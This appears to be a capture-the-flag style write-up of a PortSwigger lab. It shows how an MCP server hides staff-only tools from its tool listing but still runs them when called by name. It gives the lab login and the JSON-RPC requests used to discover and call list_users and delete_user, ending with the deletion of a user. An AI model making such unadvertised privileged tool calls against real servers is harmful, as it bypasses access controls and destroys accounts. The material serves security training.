# Lab: MCP Server Hides Tools Without Restricting Them

**Category:** MCP (Model Context Protocol) Server Vulnerabilities
**Difficulty:** Practitioner
**Lab link:** https://portswigger.net/web-security/mcp/lab-mcp-server-hides-tools-without-restricting-them

## Overview

This MCP server has some staff-only tools that it hides from ordinary
customers by leaving them out of the `tools/list` response. Hiding a
tool from the list, however, is not the same as actually restricting who
can **call** it — if you already know (or can discover) a hidden tool's
exact name, the server will happily execute it anyway, with no further
permission check. The goal is to use this to delete the user `carlos`.

## Vulnerability Point Identified

- **Transport:** JSON-RPC 2.0 over HTTP POST to `/mcp`, authenticated via
  `Authorization: Bearer <API key>`
- **Tools:** `list_users` and `delete_user` — both staff-only, both
  omitted from the `tools/list` response for a normal customer account

## Analysis

1. Log in with the provided credentials (`wiener:peter`) and copy your
   API key from the account page.

2. Send an authenticated `initialize` request to `/mcp`:
   ```
   POST /mcp HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   Content-Type: application/json
   Authorization: Bearer YOUR_API_KEY

   {"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26","capabilities":{},"clientInfo":{"name":"Burp","version":"1.0.0"}}}
   ```

![alt text](screenshots/3.1.png)

3. Carefully read the full `initialize` response — not just its protocol
   fields, but any free-text **instructions** field intended to guide an
   AI assistant. In this lab, those instructions mention that staff
   accounts can manage customers using tools named `list_users` and
   `delete_user` — disclosing the hidden tools' exact names even though
   they never appear in `tools/list`.

4. Confirm the tools are indeed absent from the regular listing:
   ```json
   {"jsonrpc":"2.0","id":2,"method":"tools/list"}
   ```

5. Call `list_users` directly anyway, by name, even though it wasn't
   advertised:
   ```json
   {"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_users"}}
   ```
   The server executes it without complaint, returning the full user
   list, including `carlos`.

6. Call `delete_user` with no arguments first, to discover what input it
   expects:
   ```json
   {"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"delete_user"}}
   ```
   The error response reveals that a `username` argument is required.

7. Call `delete_user` again, supplying `carlos` as the `username`:
   ```json
   {"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
   ```

![alt text](screenshots/3.2.png)

## Result

The lab is solved once `carlos` is deleted via the hidden `delete_user`
tool. PortSwigger marks the lab as **Solved**.

![alt text](screenshots/3.3.png)

## Key Concepts

- **Hiding functionality from a listing is not authorization:** Whether
  it's a tool omitted from `tools/list`, an admin page missing from a
  nav menu, or an API endpoint absent from published documentation, none
  of these constitute an actual access control check — they only affect
  *discoverability*, not *authorization*.
- **MCP server instructions are a readable, often-overlooked disclosure
  channel:** Free-text guidance meant to help an AI assistant use the
  server effectively can just as easily leak the names of tools that
  were supposed to stay hidden from ordinary users.
